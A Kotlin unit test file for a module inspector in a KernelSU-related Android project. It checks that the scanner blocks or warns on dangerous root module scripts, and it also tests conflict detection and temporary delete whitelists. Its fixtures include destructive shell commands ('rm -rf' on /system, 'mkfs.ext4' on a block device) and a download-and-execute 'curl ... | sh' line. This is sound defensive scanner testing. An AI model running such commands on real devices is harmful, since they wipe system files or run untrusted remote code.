package me.weishu.kernelsu.pro

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class ModuleInspectorTest {
    private fun entry(name: String, text: String? = null) =
        ModuleEntryData(name, (text?.length ?: 0).toLong(), text)

    private val prop = entry("module.prop", "id=testmod\nname=测试模块\nversion=v1\nauthor=作者\ndescription=简介\n")

    @Test fun cleanModulePasses() {
        val r = ModuleInspector.inspect(listOf(prop, entry("service.sh", "#!/system/bin/sh\necho hello\n")))
        assertEquals(RiskLevel.PASS, r.level)
        assertEquals("testmod", r.id)
    }

    @Test fun deleteSystemBlocked() {
        val r = ModuleInspector.inspect(listOf(prop, entry("customize.sh", "rm -rf /system/app/Foo\n")))
        assertEquals(RiskLevel.BLOCK, r.level)
    }

    @Test fun formatBlocked() {
        val r = ModuleInspector.inspect(listOf(prop, entry("service.sh", "mkfs.ext4 /dev/block/sda1\n")))
        assertEquals(RiskLevel.BLOCK, r.level)
    }

    @Test fun downloadExecWarns() {
        val r = ModuleInspector.inspect(listOf(prop, entry("service.sh", "curl https://example.com/x.sh | sh\n")))
        assertEquals(RiskLevel.WARN, r.level)
        assertTrue(r.networkHosts.contains("example.com"))
    }

    @Test fun conflictDetection() {
        val a = ModuleInspector.inspect(listOf(
            entry("module.prop", "id=a\nname=A\nversion=1\nmetamodule=1\n"),
            entry("system/app/Foo.apk"), entry("system.prop", "ro.x=1\n"), entry("zygisk/arm64-v8a.so"),
        ))
        val b = ModuleInspector.inspect(listOf(
            entry("module.prop", "id=b\nname=B\nversion=1\nmetamodule=1\n"),
            entry("system/app/Foo.apk"), entry("system.prop", "ro.x=2\n"), entry("zygisk/arm64-v8a.so"),
        ))
        val c = ModuleInspector.conflicts(b, listOf(a))
        assertTrue(c.any { it.level == RiskLevel.BLOCK })
        assertTrue(c.size >= 3)
    }

    @Test fun whitelistTemporaryOnly() {
        val now = 1_000_000L
        val e = WhitelistEntry("mod1", "/system/app", now + 600_000)
        assertTrue(WhitelistLogic.isDeleteAllowed("/system/app/Foo", "mod1", listOf(e), now))
        assertFalse(WhitelistLogic.isDeleteAllowed("/system/app/Foo", "mod1", listOf(e), now + 600_001))
        assertFalse(WhitelistLogic.isDeleteAllowed("/vendor/lib/x", "mod1", listOf(e), now))
        assertTrue(WhitelistLogic.isDeleteAllowed("/data/local/tmp/x", "anyone", emptyList(), now))
        assertEquals(e, WhitelistEntry.parse(e.serialize()))
    }

    @Test fun envCheckEightItems() {
        val items = EnvCheckLogic.evaluate(EnvInput(selinuxEnforcing = false, kernelVersion = "6.1"))
        assertEquals(8, items.size)
        assertEquals(RiskLevel.BLOCK, items[2].level)
    }
}
